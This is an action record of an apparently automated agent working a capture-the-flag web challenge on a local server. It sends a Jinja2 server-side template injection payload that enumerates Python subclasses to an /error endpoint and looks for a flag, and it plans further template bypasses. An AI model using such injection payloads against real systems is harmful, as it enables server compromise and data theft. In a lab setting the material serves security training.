# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无flag则尝试static目录内已知模板名或Jinja2原生语法绕过","directly_call_identifier":"error_include_flag_ssti","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"flag","method":"GET","query-params":"error_type={{''.__class__.__mro__[1].__subclasses__()}}\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"next_movements":[{"id":"ssti_dynamic_include_test","op":"doing"}]}
```

